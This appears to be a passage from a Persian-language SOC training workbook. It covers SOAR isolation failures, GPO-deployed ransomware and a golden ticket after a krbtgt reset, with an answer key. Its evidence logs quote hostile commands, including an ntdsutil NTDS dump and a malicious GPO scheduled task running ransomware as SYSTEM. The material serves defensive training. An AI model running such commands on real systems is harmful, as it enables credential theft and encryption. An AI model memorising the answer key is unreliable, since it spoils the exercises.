       MISP hash hit: C:\Users\t0.n.amini\Downloads\procdump64.exe  sha256 ...  MISP event 2618 (feed: CIRCL OSINT, tag "tool:procdump")
2027-12-07T23:07:09Z  103712  L5   containment approval requested for EX01 (case #212, expires 23:37:09)
2027-12-07T23:22:41Z  103730  L10  L3-07: L307Soar 300 executed on EX01
                                   message: "request ... EXECUTED: isolated (case 212, approved via auto-night-timeout)"
2027-12-07T23:22:44Z  103735  L8   L1-07 isolation 200 on EX01
2027-12-08T07:45Z     agent_control on manager: EX01 agent Active (keepalive every ~10 s)
```

‏E2 : ‏change‌های بعد از L3-07.

```text
CHG-2027-081  2027-09-20  "temporary": soar-ar policy l307_ar_only resource agent:id:002,004 -> agent:id:*
              reason: WS01/WS02 rebuilt as agents 013/014, isolation broke during INC-2027-012 recovery
CHG-2027-085  2027-11-22  "temporary": l307-isolate.ps1 pushed via agent.conf shared files to ALL Windows agents
              endpoint guard simplified to: if ($env:COMPUTERNAME -ne $AgentName) { exit 2 }
              Shuffle regex node widened to ^(WS\d{2}|EX01|SRV-LNX01)$  "for manual isolation from Shuffle UI"
CHG-2027-088  2027-12-01  night auto-approve (no night on-call): User Input timeout 900 s -> continue
              protected_hosts list replaced by lookup in /etc/l307/assets.csv (nightly export from CMDB at 23:00)
CHG-2027-090  2027-12-07  approved: t0.n.amini collects an Exchange process dump for Microsoft support case
```

‏E3 : ‏snippet تغییرکرده در glue (`l307-glue.py`).

```python
assets = load_assets("/etc/l307/assets.csv")          # {"EX01": {"criticality": "crown"}, ...}
crit = assets.get(name.upper(), {}).get("criticality", "normal")
if crit in ("crown", "high"):
    log("protected host, skip")
    return SKIP
```

‏E4 : لاگ‌های SHUF01.

```text
2027-12-07T22:40:17Z  kernel: EXT4-fs warning: /var/lib/docker: no space left on device   (df: 100%)
2027-12-07T23:00:02Z  l307-cmdb-export: writing /etc/l307/assets.csv ... error: [Errno 28] No space left on device
2027-12-07T23:00:04Z  l307-glue: assets loaded: 0 rows
2027-12-07T23:07:09Z  l307-glue: EX01 criticality=normal -> containment_requested
2027-12-07T23:22:09Z  shuffle: WF-L307-CONTAIN user input timeout (900s) -> continue (night mode), approved_via=auto-night-timeout
```

‏E5 : روی EX01 ‏(Hyper-V console، 08:05Z).

```text
PS> Get-NetFirewallProfile | Select Name,DefaultInboundAction,DefaultOutboundAction
Domain   Block  Block
Private  Block  Block
Public   Block  Block
PS> Get-NetFirewallRule -Group "L1-07-Isolation" | Select DisplayName,Direction,Action
L1-07 ISO out Wazuh agent   Outbound  Allow
L1-07 ISO out DC            Outbound  Allow
L1-07 ISO in DC             Inbound   Allow
PS> Test-Path C:\ProgramData\L1-07\Isolation\state.json
True
```

**چه چیزی تحویل بدهی**

1. ‏verdict دو چیز جدا : خود alert ‏103620 و رخداد قطعی.
2. چند لایه‌ی guardrail بود و هر کدام چطور از کار افتاد؟ کدام اصل طراحی نقض شد؟
3. ترتیب برگرداندن EX01، بدون از دست دادن evidence.
4. اصلاح‌ها : کدام تغییر را برمی‌گردانی و چه rule ای اضافه می‌کنی؟

---

### T-2311 : «همه را restore کردیم، باز رمز شد»

سطح : 5 از 5. فصل‌های مرتبط : L3-09، L3-08، L3-04، L3-02.
تاریخ : دوشنبه 2027-12-06.

**شکایت یا alert**

```text
Call from Mr Kazemi (Client D, ADM-D) 2027-12-06 06:10Z:
"Saturday night ransomware hit our file server and most PCs. Sunday we restored both DCs from the
 Saturday 01:00 system-state backup, rebuilt 23 PCs from the golden image, AV scan everything clean.
 This morning users found the same 23 rebuilt PCs encrypted again, same README file. What is going on?"
```

**محیط**

‏Client D (بخش 3.2). ‏contract ‏ENG-D-2027-01. ‏Wazuh مشتری rule‌های L3-09 و 103330 را دارد.
این ticket مال مشتری است. هر نمونه یا evidence ای از شبکه‌ی Client D داده‌ی محرمانه است و بیرون از scope قرارداد نمی‌رود.
فرض : ‏GPO‌ها روی clientها در startup و در refresh دوره‌ای (پیش‌فرض حدود 90 دقیقه با offset تصادفی) اعمال می‌شوند.
‏ADM-D کلاینت‌های بازسازی‌شده را یکشنبه عصر به دامنه وصل کرد و بلافاصله restart کرد.

‏**evidence داده‌شده**

‏E1 : ‏alert‌های D-SIEM1.

```text
2027-11-30T02:40:12Z  103330  L8   D-DC01  ntdsutil "ac i ntds" "ifm" "create full C:\Windows\Temp\b" q q   user CLIENTD\svc_scan
                      ADM-D note: "backup test". closed.
2027-12-01T03:12:44Z  103920  L8   D-DC01  5137 groupPolicyContainer created  CN={9A2F6C11-4E7B-4D21-8C3A-71F05B2E9D40}  by CLIENTD\svc_scan
2027-12-01T03:14:02Z  103921  L8   D-DC01  5136 gPLink modified on DC=clientd,DC=internal  by CLIENTD\svc_scan
2027-12-01T03:15:30Z  103922  L12  D-DC01  Sysmon 11  C:\Windows\SYSVOL\domain\scripts\dtel.exe
2027-12-01T03:41:17Z  103923  L12  D-WS014  \\clientd.internal\NETLOGON\dtel.exe -p D:\ -n DTEL-README.txt -t 2027-12-04T21:10:00Z   user NT AUTHORITY\SYSTEM
2027-12-01T03:41:17Z ..05:22:40  103923 x 96 hosts (D-FS01 included)
                      ADM-D note (2027-12-01 08:50Z, all of the above): "Defender telemetry, vendor rollout". closed.
2027-12-04T21:10:02Z ..21:31:50  103903 L14 on D-FS01 (mass rename *.dtel); Sysmon 11 "*.dtel" on 94 hosts
                      (2 of the 96 hosts were rebooted between 12-01 and 12-04 and were not encrypted)
```

‏E2 : ‏ADM-D، یادداشت restore.

```text
2027-12-05 06:00  D-DC01, D-DC02 restored (non-authoritative) from D-BKP01 system state of 2027-12-04 01:00
2027-12-05 09:00  D-FS01 data restored from offline copy of 2027-12-03
2027-12-05 13:00..20:00  23 PCs reimaged (golden image 2027-08), joined to domain
2027-12-05 21:00  full AV scan on DCs and FS01: clean
```

‏E3 : روی D-DC01 امروز ساعت 07:20Z (با اجازه‌ی کتبی آقای کاظمی، فقط خواندن).

```text
PS> Get-GPO -All | Sort ModificationTime | Select -Last 3 DisplayName,Id,ModificationTime
DisplayName                Id                                     ModificationTime
Default Domain Policy      31b2f340-016d-11d2-945f-00c04fb984f9   2027-06-14 09:12:00
Defender Telemetry Policy  9a2f6c11-4e7b-4d21-8c3a-71f05b2e9d40   2027-12-01 03:14:51
```

```text
\\clientd.internal\SYSVOL\clientd.internal\Policies\{9A2F6C11-4E7B-4D21-8C3A-71F05B2E9D40}\Machine\Preferences\ScheduledTasks\ScheduledTasks.xml

<ScheduledTasks clsid="{CC63F200-7309-4ba0-B154-A71CD118DBCC}">
  <ImmediateTaskV2 clsid="{9756B581-76EC-4169-9AFC-0CA8D43ADB5F}" name="DefenderTelemetry" ...>
    <Properties action="C" ...>
      <Task version="1.3"> ... <Principal><UserId>NT AUTHORITY\System</UserId> ...
        <Exec><Command>\\clientd.internal\NETLOGON\dtel.exe</Command><Arguments>-p D:\ -n DTEL-README.txt</Arguments></Exec>
      </Task>
    </Properties>
  </ImmediateTaskV2>
</ScheduledTasks>
```

```text
\\clientd.internal\NETLOGON\dtel.exe   2027-12-01 03:15:30   1,204,736 bytes   (still present)
```

‏E4 : ‏gpresult روی D-WS031 (یکی از 23 PC بازسازی‌شده).

```text
COMPUTER SETTINGS ... Applied Group Policy Objects:
    Defender Telemetry Policy
    Default Domain Policy
Last time Group Policy was applied: 2027-12-06 at 05:51:38 (UTC)
```

‏E5 : روی D-WS031، ‏Sysmon 1 و 11.

```text
2027-12-05T17:08:44Z  System 1074  restart after domain join (ADM-D imaging account)
2027-12-05T17:12:02Z  Sysmon 1   ParentImage C:\Windows\System32\svchost.exe (-k netsvcs -p -s Schedule)
                      Image \\clientd.internal\NETLOGON\dtel.exe
                      CommandLine \\clientd.internal\NETLOGON\dtel.exe -p D:\ -n DTEL-README.txt -t 2027-12-04T21:10:00Z
                      User NT AUTHORITY\SYSTEM
2027-12-05T17:12:09Z  Sysmon 11  dtel.exe -> D:\Sales\2027\Q4-forecast.xlsx.dtel   (first of 3,912)
```

‏E6 : ‏svc_scan.

```text
Get-ADUser svc_scan -Properties memberOf,pwdLastSet,Enabled
Enabled    : True
memberOf   : Domain Admins, Scan-Operators
pwdLastSet : 2025-03-02
Owner      : vendor of the old scanner, contract ended 2026
```

**چه چیزی تحویل بدهی**

1. چرا 23 PC دوباره رمز شد؟ چرا restore کمکی نکرد؟
2. ‏attack chain کامل با ATT&CK. ‏E1 ردیف اول چه معنایی برای بقیه‌ی کار دارد؟
3. ترتیب containment و eradication. کدام کار را نباید فعلاً بکنی؟
4. چه چیزی باید جلوی restore را می‌گرفت؟
5. ‏detection : کدام alert‌ها بودند و دیده نشدند، و چه rule ای کم است؟

---

### T-2312 : «‏krbtgt را reset کردیم، پس golden ticket مرده»

سطح : 5 از 5. فصل‌های مرتبط : L3-09، L3-08، L3-01.
تاریخ : سه‌شنبه 2028-01-11.

**شکایت یا alert**

```text
2028-01-11T07:03:22Z  104070  L13  D-FS01
  L3-10 (pilot at Client D): Kerberos logon with lowercase FQDN in TargetDomainName: adm.h.rostami from 10.40.10.77
ADM-D comment on the alert (07:40Z): "Impossible. We did the double krbtgt reset in December, golden tickets are dead.
                                       adm.h.rostami is on leave. Probably a sensor bug."
```

**محیط**

‏Client D بعد از T-2311. ریکاوری به سبک L3-09 انجام شد.
هر دو DC قابل نوشتن‌اند. ‏rule ‏104070 از فایل این فصل است و در Client D به‌صورت pilot نصب شده.
کار روی host‌های مشتری فقط با اجازه‌ی کتبی آقای کاظمی. ‏klist و `Get-ADUser` فقط‌خواندنی‌اند.

‏**evidence داده‌شده**

‏E1 : ‏state file اسکریپت L3-09 روی D-DC01، ‏`C:\ProgramData\L309IR\krbtgt-state.json`، خروجی `-Phase Status`. Reset1 با `-AllowMultiDc` اجرا شده بود.

```json
{
  "Incident": "INC-2027-904",
  "Reset1": { "Utc": "2027-12-07T15:02:18Z", "KvnoBefore": 2, "KvnoAfter": 3, "By": "CLIENTD\\t0.adm-d" },
  "Reset2": null,
  "MinWaitHours": 10.5
}
```

‏E2 : ‏decision log و change ticket.

```text
2027-12-08 03:05  ADM-D (night operator): ran -Phase Check before Reset2. repadmin /replsummary:
                  D-DC01 -> D-DC02  fails 4/4  error 1722 (The RPC server is unavailable). Reset2 POSTPONED until replication is OK.
2027-12-08 09:00  IR firewall rule "IR-Block-RPC-DC02" removed, replication OK (repadmin /replsummary 0 fails)
CHG-D-2027-118  "krbtgt double reset"   state: CLOSED (2027-12-09)   closed by: ADM-D (day shift)
  note: "reset done per script, see attached screenshot"   attachment: screenshot of Reset1 output
```

‏E3 : ‏metadata ‏krbtgt (امروز 08:10Z).

```text
PS> Get-ADUser krbtgt -Properties msDS-KeyVersionNumber,PasswordLastSet -Server D-DC02
msDS-KeyVersionNumber : 3
PasswordLastSet       : 2027-12-07 15:02:18Z
PS> repadmin /showobjmeta D-DC01 "CN=krbtgt,CN=Users,DC=clientd,DC=internal" | findstr unicodePwd
  ...  D-DC01  2027-12-07 15:02:18  version 2  unicodePwd
```

‏E4 : ‏D-FS01، 4624.

```text
2028-01-11T07:03:21Z  4624  LogonType 3  AuthenticationPackageName Kerberos
  TargetUserName adm.h.rostami   TargetDomainName clientd.internal   IpAddress 10.40.10.77
compare, normal logon same host same day:
2028-01-11T06:41:10Z  4624  LogonType 3  Kerberos  TargetUserName l.farahani  TargetDomainName CLIENTD
```

‏E5 : ‏DC‌ها.

```text
D-DC02  2028-01-11T07:03:20Z  4769  TargetUserName adm.h.rostami@clientd.internal  ServiceName D-FS01$  Status 0x0  TicketEncryptionType 0x12  IpAddress ::ffff:10.40.10.77
D-DC01/D-DC02  4768 for adm.h.rostami : last 2027-12-23T16:20:05Z (before leave)
adm.h.rostami : member of Domain Admins, account Enabled, pwdLastSet 2027-12-09
```

‏E6 : روی D-WS077، ‏`klist` در session ‏l.farahani (ابزار IR از راه Velociraptor D-VR1).

```text
#0>  Client: adm.h.rostami @ CLIENTD.INTERNAL
     Server: krbtgt/CLIENTD.INTERNAL @ CLIENTD.INTERNAL
     KerbTicket Encryption Type: RSADSI RC4-HMAC(NT)
     Start Time: 1/11/2028 6:58:02 (local)
     End Time:   1/9/2038 6:58:02 (local)
     Renew Time: 1/9/2038 6:58:02 (local)
```

‏E7 : ‏D-WS077.

```text
2028-01-11T06:57:40Z  Sysmon 1  powershell.exe -> rundll32.exe ... (command line truncated by ADM-D before sharing)
                      User CLIENTD\l.farahani   IntegrityLevel High
2028-01-11T06:55:12Z  4624  LogonType 10  l.farahani  from 10.40.10.12 (D-WS012)
```

**چه چیزی تحویل بدهی**

1. ‏ADM-D درست می‌گوید؟ ثابت کن ticket از کدام key امضا شده.
2. چرا Reset1 تنها کافی نیست؟ (password history در krbtgt)
3. ترتیب اقدام امروز، با زمان‌بندی. چه چیزی را قبل از Reset2 چک می‌کنی؟
4. ‏golden ticket نشانه‌ی چه چیزی است؟ چه چیزهای دیگری را باید فرض کنی؟
5. ‏detection : چه چیزی را هر روز می‌سنجی تا این دوباره پیش نیاید؟

یک جزئیات عمداً نیامده : نحوه‌ی ساختن ticket جعلی و فرمان‌های ابزارهای آن. defender فقط به اثرهای آن در log و klist نیاز دارد.

---

## 5. بخش مصاحبه : ticket زنده

در این بخش مصاحبه‌گر ticket را شفاهی تعریف می‌کند و هر چند دقیقه می‌پرسد «قدم بعدی‌ات چیست؟».
جواب‌ها در «پاسخ‌نامه‌ی مصاحبه» آخر فصل است.
بلند جواب بده و زمان بگیر. جواب خوب برای هر مرحله زیر 2 دقیقه است.

**مصاحبه‌ی 1 (از T-2301)** [L3]
«بعد از یک حادثه دو کلاینت را از نو ساختیم. analytic شبانه‌ی ما، که جفت‌های parent-child تازه را نسبت به هفته‌ی قبل پیدا می‌کند، 61 جفت تازه داده. همکارت می‌گوید مهاجم هنوز داخل است. قدم اولت؟»
بعد : «همکارت پیشنهاد می‌کند هر 61 جفت را برای همیشه allowlist کنیم. یکی از آن‌ها WmiPrvSE به PowerShell است. چه می‌گویی؟»

**مصاحبه‌ی 2 (از T-2304)** [L2]
«ساعت 2 صبح روی یک کلاینت 1102 داریم، چند ثانیه بعد سرویس agent ‏Wazuh متوقف شده. صبح helpdesk ماشین را restart کرده و agent برگشته. تحلیل‌گر شب می‌گوید همه چیز پاک شده و باید reimage کنیم. قدم بعدی‌ات؟»
بعد : «‏Wazuh از 02:14 تا 06:31 هیچ رکوردی از آن host ندارد. یعنی مهاجم رفته؟»

**مصاحبه‌ی 3 (از T-2308)** [L2/L3]
«یک compromise assessment با Velociraptor انجام دادیم. hunt نوشته "4 از 4 تمام شد، صفر ردیف". گزارش رفت برای board. فردا یک alert روی کلاینتی آمد که در همان hunt نبود. چه شد و قدم بعدی‌ات چیست؟»
بعد : «چطور گزارش بعدی را می‌نویسی که این تکرار نشود؟»

**مصاحبه‌ی 4 (از T-2310)** [L3]
«شب، SOAR ما سرور Exchange را isolate کرد. طراحی اولیه فقط ایستگاه‌های کاری را مجاز می‌دانست. صبح mail کل شرکت قطع است. قدم اولت؟»
بعد : «علت این بود که یک فایل CSV دارایی‌ها خالی load شد و glue همه را "normal" فرض کرد. اصلاح طراحی چیست؟»

**مصاحبه‌ی 5 (از T-2312)** [L3]
«پنج هفته پیش بعد از یک باج‌افزار krbtgt را reset کردیم. امروز یک logon ‏Kerberos از حساب admin ای داریم که در مرخصی است، بدون هیچ 4768 ای. تیم IT می‌گوید golden ticket ممکن نیست چون reset کرده‌ایم. چه کار می‌کنی؟»
بعد : «‏Reset دوم را الان می‌زنی؟ کاربران قطع می‌شوند؟»

---

## پاسخ‌نامه‌ی ticket‌ها

قالب هر پاسخ : قدم‌های بررسی به ترتیب، verdict، آن‌چه دروغ گفت، علت یا attack chain با ATT&CK v20.1، containment و remediation، detection ای که باید می‌گرفت، و درس junior در برابر senior.
‏rule‌های detection در `L3-10-wazuh-rules.xml` (بازه‌ی 104000 تا 104099) و `L3-10-sigma-rules.yml` هستند.
انتخاب بازه : هر فصل L3-0N بازه‌ی 103N00 را گرفته است و L3-09 تا 103950 رفته. بازه‌ی 104000 تا 104099 خالی است.
‏ID های تکنیک با mapping همین دفترچه برای v20.1 نوشته شده‌اند، از جمله T1685.005 برای پاک کردن event log ویندوز و T1685 برای از کار انداختن ابزار امنیتی (L2-02، L3-02).

---

### پاسخ T-2301

**قدم‌های بررسی**

1. قبل از هر چیز سرآیند job را بخوان (E1). پنجره‌ی baseline ‏2027-09-13 تا 2027-09-20 است.
2. این پنجره را کنار E4 بگذار. در آن هفته سه چیز رخ داده : فعالیت مهاجم (09-13 تا 09-16)، خاموشی و rebuild ‏(09-16 تا 09-18)، و فقط یکی دو روز کار عادی روی image تازه.
3. پس baseline برای WS01 و WS02 تقریباً خالی یا آلوده است. «تازه» در این هفته یعنی «روی image تازه برای اولین بار دیده شد»، نه «غیرعادی».
4. ردیف‌ها را با دفتر تغییرات تطبیق بده : ردیف 1 و 2 کلاینت Velociraptor نصب‌شده بعد از rebuild است. ردیف 3، 5، 7 و 10 کارهای عادی Windows روی image تازه با CU جدید است. ردیف 9 همان CHG-2027-082 ‏(CorpInventory 2.0 به‌شکل service) است. ردیف 11 همان HD-5498 است.
5. ردیف 8 را جدا بررسی کن (E3) : ‏`WmiPrvSE` به PowerShell با اسکریپت `L3-01-Get-TaskInventory.ps1` و خروجی در پوشه‌ی H-2027-019. این همان hunt تأیید پس از حادثه است که b.tehrani با hd.ops زد. زمان و پوشه با E4 جور است. یک تماس کوتاه با b.tehrani کافی است.
6. ردیف 12 روی DC01 : ‏`wmiadap.exe` از svchost کار عادی WMI روی سروری است که تازه restore شده.
7. ‏49 ردیف دیگر را هم همین‌طور نگاه کن. معیار بستن : هر ردیف یا به یک change ثبت‌شده وصل می‌شود، یا به رفتار شناخته‌شده‌ی Windows با prevalence ‏2 از 2، یا جدا triage می‌شود.
8. حالا E5 را بخوان. baseline شامل جفت‌های خود مهاجم است : `nsupd.exe`، `wuh.exe` از NETLOGON، و `wmiprvse ‏→ ntdsutil` روی DC01.
9. نتیجه‌ی 8 این است که اگر مهاجم در هفته‌ی 09-20 تا 09-27 همان جفت‌ها را تکرار می‌کرد، analytic آن‌ها را «تازه» نمی‌دید. این یک FN واقعی است.
10. ‏allowlist را بررسی کن. allowlist بدون انقضا و فقط بر اساس جفت parent-child، به‌خصوص برای ردیف 8، یعنی کور کردن دائمی analytic در برابر T1047.

**verdict**

ادعای «مهاجم هنوز داخل است» : false positive.
جفت‌های تازه : benign، ناشی از baseline drift بعد از rebuild و دو change ثبت‌شده.
‏severity ‏P4 برای خود alert. ولی یک یافته‌ی P3 برای detection engineering : baseline آلوده.
اطمینان : متوسط تا بالا، به شرط این‌که 49 ردیف باقی‌مانده هم با همین معیار بسته شوند. اگر حتی یک ردیف توضیح نداشت، verdict برای آن ردیف جداست.

**چه چیزی دروغ گفت**

برچسب «new» در 103112. analytic «تازه بودن» را اندازه می‌گیرد، نه «بد بودن».
‏baseline یک فرض پنهان دارد : هفته‌ی قبل عادی بوده. در این هفته هر دو طرف این فرض شکسته : هفته‌ی قبل نه عادی بود و نه تمیز.

**علت**

‏baseline drift : جمعیت host عوض شد (image تازه، CU تازه، agent تازه، نرم‌افزار تازه). مقایسه‌ی 7 روز با 7 روز قبل برای host ای که 9 روز عمر دارد معنا ندارد.
‏baseline poisoning : پنجره‌ی مرجع فعالیت مهاجم INC-2027-012 را در خود دارد (E5).
‏ATT&CK : برای 61 جفت هیچ. جفت‌های آلوده‌ی E5 مال حادثه‌ی قبل‌اند : T1047 و T1003.003 روی DC01، T1484.001 برای `wuh.exe` در NETLOGON (L3-09).

**containment و remediation**

1. ‏P1 نکن. INC-2027-012 را باز نکن. rebuild دوباره هیچ چیز را حل نمی‌کند و image تازه همان 61 جفت را دوباره می‌سازد.
2. ‏allowlist پیشنهادی را رد کن. به‌جایش هر استثنا شرط دقیق داشته باشد (parent، image، command line یا hash اسکریپت، user)، صاحب داشته باشد، و تاریخ انقضا داشته باشد. همان قالب DE-2027-006 در L3-02.
3. یک فهرست «never allowlist» در hunt-stack بساز : ‏`wmiprvse`، `wsmprovhost`، `services.exe` و برنامه‌های Office وقتی به shell یا LOLBin می‌رسند. این جفت‌ها همیشه با command line نگاه می‌شوند، نه با جفت.
4. پنجره‌ی 2027-09-13 تا 2027-09-18 را در baseline «tainted» علامت بزن و از محاسبه بیرون بگذار.
5. سه هفته‌ی آینده : ‏baseline را از داده‌ی بعد از rebuild بساز (از 2027-09-19). تا وقتی 14 روز داده‌ی تمیز نداری، خروجی را «learning» علامت بزن و به ticket وصل نکن. هر شب خروجی را با دفتر تغییرات join کن.
6. ‏archives بعد از 21 روز پاک می‌شود. یک baseline ثابت از هفته‌ی تمیز را به‌شکل فایل نگه دار تا با ISM پاک نشود.

**detection**

اصلاح در خود analytic است، نه یک rule تازه.
‏`L3-01-hunt-stack.py` به دو گزینه نیاز دارد : حذف بازه‌ی tainted از baseline، و فهرست never-allowlist. این دو در «افزوده‌ها» به‌عنوان پیشنهاد برای L3-01 آمده‌اند، بدون تغییر فایل آن فصل.
برای جفت‌های حساس، rule‌های زنده بهتر از analytic اند : 103320 ‏(L3-03) و 103252 ‏(L3-02) همین الان WmiPrvSE به shell را پوشش می‌دهند.

**درس**

موقعیت : یک analytic مبتنی بر baseline بعد از یک تغییر بزرگ ناگهان پر می‌شود.
‏junior : یا همه را حمله می‌بیند، یا همه را برای همیشه allowlist می‌کند.
‏senior : اول می‌پرسد baseline از چه دوره‌ای آمده و در آن دوره چه رخ داده. drift را با change log توضیح می‌دهد و poisoning را جدا گزارش می‌کند.
درس : هر analytic «تازه در برابر قبل» فقط به اندازه‌ی تمیزی «قبل» درست است.

---

### پاسخ T-2302

**قدم‌های بررسی**

1. فرضیه‌ی «مهاجم logging را خاموش کرده» را با داده بسنج. E1 نشان می‌دهد `auth.log` پر است. E3 نشان می‌دهد agent همه چیز را می‌فرستد. پس log خاموش نیست.
2. ‏E3 را دقیق بخوان : 1,431 سند با `program_name` برابر `sshd-session` و بدون decoder. آخرین سند `sshd` در 2027-09-28T09:41:12Z، همان روز CHG-2027-093.
3. ‏E4 علت را ثابت می‌کند : همان خط با `sshd-session` به هیچ decoder ای نمی‌خورد. با `sshd` به decoder ‏sshd و rule ‏5710 می‌رسد.
4. ریشه : ‏OpenSSH از نسخه‌ی 9.8 بخش احراز هویت را به برنامه‌ی جدای `sshd-session` منتقل کرد و log‌ها با این نام نوشته می‌شوند. ابزارهایی مثل fail2ban مجبور شدند الگوی خود را به `sshd(?:-session)?` تغییر دهند. فرض این ticket این است که Ubuntu 26.04 نسخه‌ای بعد از 9.8 دارد و decoder ‏Wazuh روی manager شما هنوز فقط `sshd` را می‌شناسد. این را روی manager خودت با grep تأیید کن (بخش جزئیات نامطمئن).
5. ‏silence check را بفهم : این check حجم event را می‌سنجد. ‏CRON و systemd همچنان می‌آمدند، پس سبز بود. silence check «parse شدن» را نمی‌سنجد.
6. ‏canary ‏101302 دقیقاً همین را می‌سنجد و سه هفته پشت سر هم FAIL بود. هر بار «flaky» نوشته شد، بدون RCA.
7. حالا خود تلاش‌ها : در archives روی `full_log` جست‌وجو کن، نه روی فیلدهای decode‌شده. `agent.name:SRV-LNX01 AND full_log:*sshd-session*` و بعد خط‌های `Accepted` را از کل بازه‌ی 2027-09-28 تا امروز بیرون بکش.
8. منبع مستقل : Zeek ‏ssh.log روی so01 برای 10.10.99.5 به 10.10.10.30:22، با `auth_success` و `auth_attempts`. و روی host : `last` و `lastb`، و `journalctl -u ssh` (نام unit در Ubuntu `ssh` است).
9. حساب‌ها : ‏`oracle` وجود ندارد، `deploy` قفل است، `analyst` حساب واقعی است. تلاش برای `analyst` مهم‌ترین است.
10. ‏scope کوری : 21 روز، همه‌ی rule‌های sshd روی SRV-LNX01، از جمله 5715 (ورود موفق). یعنی در این 21 روز ورود موفق از هر جایی هم alert نداشته است.

**verdict**

‏«مهاجم logging را خاموش کرده» : false positive. هیچ نشانه‌ی T1685.006 نیست.
تلاش‌های 10.10.99.5 : true positive برای brute force و حدس نام کاربری، ناموفق تا جایی که evidence نشان می‌دهد. ‏severity ‏P3.
کوری detection : یافته‌ی جدا با severity ‏P2 برای SOC، چون 21 روز هر حمله‌ی SSH روی این host نامرئی بود.
اطمینان «ناموفق» : متوسط تا بالا، بعد از تأیید Zeek و `last`. اگر یک `Accepted` از منبع ناشناس پیدا شد، verdict عوض می‌شود.

**چه چیزی دروغ گفت**

‏silence check سبز بود، چون حجم را می‌شمرد، نه معنا را.
‏«صفر alert» هم دروغ گفت : صفر alert یعنی صفر تطبیق rule، نه صفر حمله.

**علت**

تغییر قالب log بعد از upgrade : نام برنامه از `sshd` به `sshd-session` تغییر کرد و decoder دیگر match نشد.
فرایند : قالب post-change در CHG-2027-093 هیچ check ای برای detection نداشت (E6). canary سه بار FAIL شد و برچسب flaky گرفت.
‏ATT&CK برای مهاجم : T1110.001 (password guessing) و حدس نام کاربری، از 10.10.99.5. برای کوری : هیچ technique مهاجمی، خطای خود ما.

**containment و remediation**

1. فوری : ‏10.10.99.0/24 روی MikroTik به SSH سرور بسته است؟ اگر نه، ببند. `PasswordAuthentication` را روی SRV-LNX01 به `no` برگردان (از L3-06 باز مانده بود) و فقط key را مجاز کن.
2. فوری : ‏rule‌های 104000 تا 104002 از `L3-10-wazuh-rules.xml` را به‌عنوان پل موقت نصب کن. این rule‌ها روی `program_name` برابر `sshd-session` و متن خط کار می‌کنند و به decoder ‏sshd وابسته نیستند. با wazuh-logtest و خط‌های E1 تست کن.
3. ریشه‌ای : اول ببین ruleset تازه‌ی Wazuh خودش `sshd-session` را پشتیبانی می‌کند یا نه : `grep -rn "sshd-session" /var/ossec/ruleset/decoders/`. اگر بله، ruleset را به‌روز کن و پل موقت را retire کن. اگر نه، یک decoder محلی که هر دو نام را بپذیرد و فیلدهای srcip و srcuser را بیرون بکشد، با تست logtest، از راه lifecycle ‏L3-02.
4. فرایند upgrade : هر change روی OS یا نرم‌افزار منبع log باید یک بخش «detection checks» داشته باشد : canary مربوط، logtest روی یک خط نمونه از log جدید، و شمارش «سند بدون decoder» به تفکیک `program_name`.
5. ‏canary : یک FAIL ‏canary یعنی rule کور است تا خلافش ثابت شود. «flaky» فقط بعد از RCA نوشته می‌شود.
6. بعد از اصلاح، archives کل 21 روز را با query روی `full_log` دوباره hunt کن و نتیجه را در ticket بنویس.

**detection**

‏104000 : خط `Failed password` یا `Invalid user` از `sshd-session`، level 5.
‏104001 : 8 بار 104000 در 120 ثانیه روی همان agent، level 10.
‏104002 : `Accepted` از `sshd-session` برای منبع 10.10.99.x، level 12.
یک check سلامت پیشنهادی برای L3-08 : شمارش روزانه‌ی سندهای archives بدون `decoder.name` به تفکیک `predecoder.program_name`، با هشدار وقتی یک program_name تازه با بیش از 100 سند در روز ظاهر شود. (پیشنهاد در افزوده‌ها.)

**درس**

موقعیت : یک منبع log سبز است، ولی rule‌هایش ساکت‌اند.
‏junior : به «source OK» اعتماد می‌کند و ساکتی rule را نشانه‌ی امنیت می‌گیرد.
‏senior : می‌داند «رسیدن event» و «parse شدن event» دو سنجش جدا هستند، و canary قرمز را باگ detection می‌بیند، نه نویز.
درس : هر upgrade منبع log یک تغییر detection است، حتی اگر کسی به rule دست نزده باشد.

---

### پاسخ T-2303

**قدم‌های بررسی**

1. ‏query را کنار سند واقعی بگذار (E3 در برابر E5). در query فیلد `ScriptBlockText` است. در سند فیلد `data.win.eventdata.scriptBlockText` است.
2. ‏E7 این را ثابت می‌کند : فیلد بالایی `ScriptBlockText` در index اصلاً وجود ندارد (`{}`). پس query روی هر بازه و هر داده‌ای صفر می‌داد.
3. علت اول : pipeline ‏pySigma ‏L3-02 برای `ScriptBlockText` mapping ندارد و برای logsource ‏`ps_script` هم شرطی اضافه نمی‌کند. sigma-cli فیلد بی‌mapping را بدون خطا با همان نام عبور داد. این رفتار را روی نسخه‌ی خودت تأیید کن (جزئیات نامطمئن).
4. حالا فرض کن فیلد درست بود. علت دوم : فیلد از نوع `keyword` است. wildcard روی keyword به‌طور پیش‌فرض به بزرگی و کوچکی حروف حساس است. سند E5 `-useragent` دارد، query `-UserAgent`. باز هم miss.
5. علت سوم : ‏PowerShell بزرگی و کوچکی نام پارامتر را نادیده می‌گیرد و مهاجم هم. یک hunt روی متن PowerShell باید case-insensitive باشد، و حتی آن هم در برابر `'Device'+'Sync/'` یا Base64 کور است. این را در محدودیت‌های گزارش بنویس.
6. علت چهارم، روش : ‏positive control اجرا نشد (E1). یک بار اجرای query روی یک رخداد شناخته‌شده، علت 1 را در یک دقیقه نشان می‌داد.
7. علت پنجم، احتمالی : script block بلند ممکن است چند بخش شود (`messageTotal` بزرگ‌تر از 1)، و رشته‌ی جست‌وجو بین دو بخش بیفتد. اگر برای این فیلد `ignore_above` تنظیم شده باشد، مقدار بلندتر اصلاً index نمی‌شود. هر دو را در template ‏index خودت چک کن.
8. ‏alert امروز را verify کن : ‏103300 با marker ‏`L303-EMU-S03-20271006T101420Z` چهار ثانیه قبل از 103630، همان host، همان زمان run log ‏EP-2027-02.
9. یک شاهد مستقل برای سؤال مدیر : rule ‏103630 از L3-06 روی همین رفتار زنده است و level 12 دارد. تاریخچه‌ی `rule.id:103630` در wazuh-alerts در 90 روز گذشته، جوابی مستقل از query شکسته است.

**verdict**

‏alert ‏103630 امروز : benign true positive، شبیه‌سازی purple team با ROE و marker.
‏HR-2027-031 : نتیجه‌ی «0 hits, HIGH confidence» نامعتبر است. این hunt چیزی را رد نکرده است.
جواب مدیر : «نه، جواب جمعه پابرجا نیست. جمعه نمی‌دانستیم.» بعد جواب تازه با شاهد.

**چه چیزی دروغ گفت**

